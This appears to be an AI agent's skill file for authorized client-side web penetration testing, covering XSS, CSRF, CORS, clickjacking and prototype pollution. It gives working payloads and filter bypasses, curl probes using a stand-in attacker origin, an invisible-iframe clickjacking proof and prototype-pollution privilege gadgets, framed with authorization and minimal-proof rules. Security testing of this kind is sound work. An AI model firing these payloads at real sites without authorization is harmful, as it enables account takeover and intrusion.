---
name: client-side
description: Client-side testing — reflected/stored/DOM XSS, CSRF, CORS misconfiguration, clickjacking, prototype pollution. Use when probing a browser-facing app on an authorized target.
---

# Client-side

Test the browser-facing surface of a target you are authorized to test.

## Scope

Only test a target the operator names as authorized.

## Techniques and checks

### XSS — reflected, stored, DOM
- Reflected: send a marker in each parameter, confirm it comes back unescaped.
  `curl "https://TARGET/?q=xssTEST123" | grep -i xssTEST123`
- Stored: submit the payload through the writing endpoint, then fetch the page that renders it.
- DOM: read the page scripts for sinks fed by `location.search`/`hash`/`event.data` — `innerHTML`, `document.write`, `eval`, jQuery `$()`, `.attr('href',...)`.
- Canonical payloads (one works in most contexts):
  `<img src=x onerror=alert(1)>` · `<svg onload=alert(1)>` · `"><script>alert(1)</script>` · `javascript:alert(1)`
  - `innerHTML` sink: `<img src=x onerror=alert(1)>` (a `<script>` tag will not fire).
  - AngularJS: `{{$on.constructor('alert(1)')()}}`.
- Filter bypass: case `<ScRiPt>`, no-space `<img/src=x/onerror=alert(1)>`, no-paren `<svg onload=alert`1`>`, attribute breakout `&apos;-alert(1)-&apos;`.

### CSRF
- Vulnerable when any holds: no anti-CSRF token in the POST body; an invalid token still succeeds; removing the token still succeeds; another user's token is accepted; `GET` performs the action; removing `Referer` still succeeds.
- Confirm with curl by replaying the state-changing request with the token altered or dropped:
  `curl -i -X POST https://TARGET/change-email -b 'session=...' --data 'email=a@b.c'`
- PoC: an auto-submitting form to the action with the attacker's values.

### CORS
- Replay an authenticated endpoint with an attacker origin:
  `curl -i -H "Origin: https://evil.example" -H "Cookie: session=..." https://TARGET/api/userdata`
- Exploitable when the response reflects `Access-Control-Allow-Origin: https://evil.example` AND `Access-Control-Allow-Credentials: true`.
- Not exploitable with `ACAO: *` (no credentials) or a strict static allowlist.
- Origins to try: `null`, `http://TARGET` (downgrade), `https://TARGET.evil.example` (suffix), `https://eviltarget.example` (prefix), `https://sub.TARGET` (subdomain trust).

### Clickjacking
- Check framing headers:
  `curl -sI https://TARGET/account | grep -i 'x-frame-options\|content-security-policy'`
- Vulnerable when neither `X-Frame-Options: DENY|SAMEORIGIN` nor CSP `frame-ancestors` is set and the page renders in an iframe.
- PoC: `<iframe src="https://TARGET/account" style="opacity:0.0001;position:relative;z-index:2;width:500px;height:700px"></iframe>` over a decoy.

### Prototype pollution
- Client: add `?__proto__[ppTest]=polluted` to the URL, then check `Object.prototype.ppTest` is set.
- Server: `curl -s -X POST https://TARGET/api -H 'Content-Type: application/json' -d '{"__proto__":{"json spaces":10}}'` — extra indentation in the response signals pollution.
- Privilege gadgets: `{"__proto__":{"isAdmin":true,"role":"admin"}}`.
- XSS gadget: `?__proto__[transport_url]=data:,alert(1);//` (keep the trailing `//`).

## Workflow

1. Map input vectors: parameters, forms, fragments, `postMessage`, JSON bodies.
2. For each, classify the sink context: HTML, attribute, URL, JS, CSS.
3. Note defenses: encoding, CSP, `SameSite`, framing headers, sanitizers.
4. Fire the canonical check for the class, then a context-fit payload.
5. Confirm execution or the misconfigured header, and capture the evidence.

## Tooling in Travail

- Run detection from the sandbox shell with `curl`: inspect the reflected/stored body and the response headers (`ACAO`/`ACAC`, `X-Frame-Options`, CSP `frame-ancestors`). The shell is root, has network, and lasts until the container stops.
- The browser tools drive real Chrome: use them to render a PUBLIC target and confirm JS actually executes (XSS/DOM sinks, an `alert`, a framed page). Screenshots go to the model, not a file.
- The browser tools refuse localhost and private/internal IPs. For a local target, confirm by hand from the shell — read the reflected/stored response body and the headers with `curl`; do not expect browser rendering.
- No subagents, no parallel runs: the operator drives one check at a time.

## Evidence

Write each finding to a file under the project (`/workspace`): the request, the response excerpt or header, the payload, and how execution was confirmed.

## Rules

- Only test a target the operator is authorized to test.
- Use the smallest proof — an `alert(1)` or a reflected marker — not a destructive payload.
